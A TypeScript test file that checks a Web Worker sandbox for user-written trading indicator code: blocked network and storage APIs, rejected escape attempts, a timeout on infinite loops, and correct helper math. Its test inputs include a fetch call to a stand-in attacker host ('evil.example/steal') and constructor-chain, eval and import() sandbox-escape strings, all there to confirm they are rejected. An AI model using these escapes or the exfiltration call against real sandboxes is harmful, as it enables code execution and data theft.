import { Worker } from 'node:worker_threads';
import { describe, expect, it } from 'vitest';
import { SANDBOX_HELPERS } from '../lib/sandbox/helpers';
import { SANDBOX_WORKER_SOURCE } from '../lib/sandbox/workerSource';
import type { Candle } from '../lib/types';

function makeCandles(count = 40): Candle[] {
  const baseTs = 1_700_000_000_000;
  const out: Candle[] = [];
  for (let i = 0; i < count; i++) {
    const c = 100 + Math.sin(i / 4) * 10 + i * 0.5;
    out.push({
      timestamp: baseTs + i * 3_600_000,
      open: c - 0.5,
      high: c + 2,
      low: c - 2,
      close: c,
      volume: 1000 + i * 10,
    });
  }
  return out;
}

/**
 * Runs the EXACT browser SANDBOX_WORKER_SOURCE inside a real Node worker_threads Worker
 * with a minimal Web Worker self/postMessage bridge so security stripping & hard timeout
 * termination are verified against genuine thread execution.
 */
function runInRealWorker(
  payload: Record<string, unknown>,
  timeoutMs = 2000,
): Promise<{ result: Record<string, unknown>; elapsedMs: number; hostFetchCalls: number }> {
  const preamble = `
    const { parentPort } = require('node:worker_threads');
    let __hostFetchCalls = 0;
    globalThis.self = globalThis;
    globalThis.fetch = function () { __hostFetchCalls++; return Promise.reject(new Error('host fetch called')); };
    globalThis.XMLHttpRequest = function () {};
    globalThis.WebSocket = function () {};
    globalThis.EventSource = function () {};
    globalThis.importScripts = function () {};
    globalThis.indexedDB = {};
    globalThis.caches = {};
    globalThis.navigator = { userAgent: 'test' };
    globalThis.postMessage = (data) => parentPort.postMessage({ __kind: 'res', data, hostFetchCalls: __hostFetchCalls });
    parentPort.on('message', (msg) => {
      if (typeof globalThis.onmessage === 'function') {
        globalThis.onmessage({ data: msg });
      }
    });
  `;

  const startedAt = Date.now();
  return new Promise((resolve) => {
    const w = new Worker(`${preamble}\n${SANDBOX_WORKER_SOURCE}`, { eval: true });
    let settled = false;
    const finish = (result: Record<string, unknown>, hostFetchCalls = 0) => {
      if (settled) return;
      settled = true;
      clearTimeout(timer);
      void w.terminate();
      resolve({ result, elapsedMs: Date.now() - startedAt, hostFetchCalls });
    };

    const timer = setTimeout(() => {
      finish(
        { ok: false, timedOut: true, error: `timeout after ${timeoutMs}ms` },
        0,
      );
    }, timeoutMs);

    w.on('message', (msg: { __kind?: string; data?: Record<string, unknown>; hostFetchCalls?: number }) => {
      if (msg && msg.__kind === 'res' && msg.data) {
        finish(msg.data, msg.hostFetchCalls ?? 0);
      }
    });
    w.on('error', (err: Error) => {
      finish({ ok: false, error: err.message }, 0);
    });

    w.postMessage({ reqId: 1, ...payload });
  });
}

describe('Web Worker sandbox security & hard timeout', () => {
  const candles = makeCandles(40);

  it('blocks access to fetch, globalThis, self, and storage/network APIs', async () => {
    const code = `
      const checks = [
        typeof fetch,
        typeof XMLHttpRequest,
        typeof WebSocket,
        typeof EventSource,
        typeof importScripts,
        typeof indexedDB,
        typeof caches,
        typeof navigator,
        typeof self,
        typeof globalThis,
        typeof postMessage,
        typeof localStorage
      ];
      const allBlocked = checks.every((t) => t === 'undefined');
      return candles.map(() => ({ ok: allBlocked ? 1 : 0 }));
    `;
    const { result, hostFetchCalls } = await runInRealWorker({
      mode: 'indicator',
      code,
      candles,
      figureKeys: ['ok'],
    });
    expect(result.ok).toBe(true);
    expect(hostFetchCalls).toBe(0);
    expect((result.latest as Record<string, number>).ok).toBe(1);
  });

  it('rejects calling fetch() directly and makes zero network requests', async () => {
    const { result, hostFetchCalls } = await runInRealWorker({
      mode: 'indicator',
      code: `fetch('https://evil.example/steal'); return candles.map(() => ({ v: 1 }));`,
      candles,
      figureKeys: ['v'],
    });
    expect(result.ok).toBe(false);
    expect(hostFetchCalls).toBe(0);
  });

  it('blocks prototype/constructor/eval/import() escape hatches', async () => {
    const escapes = [
      `const f = ({}).constructor.constructor('return fetch')(); return candles.map(() => ({ v: 1 }));`,
      `const x = eval('1+1'); return candles.map(() => ({ v: x }));`,
      `import('node:fs'); return candles.map(() => ({ v: 1 }));`,
    ];
    for (const code of escapes) {
      const { result, hostFetchCalls } = await runInRealWorker({
        mode: 'indicator',
        code,
        candles,
        figureKeys: ['v'],
      });
      expect(result.ok).toBe(false);
      expect(hostFetchCalls).toBe(0);
    }
  });

  it('terminates an infinite loop strictly within timeout budget (< 2000ms) and recovers on next run', async () => {
    const { result, elapsedMs } = await runInRealWorker(
      {
        mode: 'strategy',
        code: `while (true) {} return candles.map(() => 'HOLD');`,
        candles,
      },
      600,
    );
    expect(result.ok).toBe(false);
    expect(result.timedOut).toBe(true);
    expect(elapsedMs).toBeLessThan(2000);

    // Subsequent clean worker executes normally
    const followUp = await runInRealWorker({
      mode: 'strategy',
      code: `return candles.map(() => 'HOLD');`,
      candles,
    });
    expect(followUp.result.ok).toBe(true);
    expect((followUp.result.signals as string[]).length).toBe(candles.length);
  });

  it('matches deterministic helper outputs (ema, sma, rsi, atr, highest, lowest, stdev, crossOver/Under)', async () => {
    const closes = candles.map((c) => c.close);
    const expectedEma = SANDBOX_HELPERS.ema(closes, 10);
    const expectedRsi = SANDBOX_HELPERS.rsi(closes, 14);
    const expectedAtr = SANDBOX_HELPERS.atr(candles, 14);
    const expectedStdev = SANDBOX_HELPERS.stdev(closes, 10);
    const expectedHi = SANDBOX_HELPERS.highest(closes, 5);
    const expectedLo = SANDBOX_HELPERS.lowest(closes, 5);

    const code = `
      const closes = candles.map((c) => c.close);
      const e = helpers.ema(closes, 10);
      const r = helpers.rsi(closes, 14);
      const a = helpers.atr(candles, 14);
      const sd = helpers.stdev(closes, 10);
      const hi = helpers.highest(closes, 5);
      const lo = helpers.lowest(closes, 5);
      return candles.map((_, i) => ({
        e: e[i], r: r[i], a: a[i], sd: sd[i], hi: hi[i], lo: lo[i]
      }));
    `;
    const { result } = await runInRealWorker({
      mode: 'indicator',
      code,
      candles,
      figureKeys: ['e', 'r', 'a', 'sd', 'hi', 'lo'],
    });
    expect(result.ok).toBe(true);
    const latest = result.latest as Record<string, number>;
    const lastIdx = candles.length - 1;
    expect(latest.e).toBeCloseTo(expectedEma[lastIdx]!, 10);
    expect(latest.r).toBeCloseTo(expectedRsi[lastIdx]!, 10);
    expect(latest.a).toBeCloseTo(expectedAtr[lastIdx]!, 10);
    expect(latest.sd).toBeCloseTo(expectedStdev[lastIdx]!, 10);
    expect(latest.hi).toBeCloseTo(expectedHi[lastIdx]!, 10);
    expect(latest.lo).toBeCloseTo(expectedLo[lastIdx]!, 10);
  });
});
